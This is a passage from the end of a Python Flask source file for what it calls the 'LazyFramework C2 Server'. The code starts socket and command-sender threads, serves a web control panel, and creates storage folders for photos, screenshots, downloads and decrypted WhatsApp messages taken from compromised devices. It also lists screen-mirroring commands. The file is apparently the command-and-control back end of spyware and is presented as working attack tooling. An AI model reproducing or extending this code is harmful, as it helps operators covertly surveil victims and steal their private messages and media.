    digit_groups = int((len(str(size)) - 1) / 3)
    return f"{size / (1024 ** digit_groups):.1f} {units[digit_groups]}"

# ==================== ERROR HANDLERS ====================
@app.errorhandler(404)
def not_found(error):
    return jsonify({'error': 'Not found'}), 404

@app.errorhandler(500)
def server_error(error):
    return jsonify({'error': 'Server error'}), 500

# ==================== MAIN ====================
if __name__ == '__main__':
    init_db()

    for folder in ['photos', 'screenshots', 'downloads', 'whatsapp_messages', 'whatsapp_decrypted', 'whatsapp_info']:
        os.makedirs(folder, exist_ok=True)
        logger.info(f"📁 Directory ready: {folder}/")

    socket_thread = threading.Thread(target=socket_server, daemon=True)
    socket_thread.start()

    sender_thread = threading.Thread(target=command_sender, daemon=True)
    sender_thread.start()

    logger.info("🚀 LazyFramework C2 Server Starting")
    logger.info(f"🌐 Web interface: http://{C2_HOST}:5000")
    logger.info(f"📡 Socket server: {C2_HOST}:{C2_PORT}")
    logger.info("📸 Screen Mirror: SCREEN_START, SCREEN_STOP, SCREEN_PAUSE, SCREEN_RESUME")

    app.run(
        host='0.0.0.0',
        port=5000,
        debug=False,
        threaded=True,
        use_reloader=False
    )
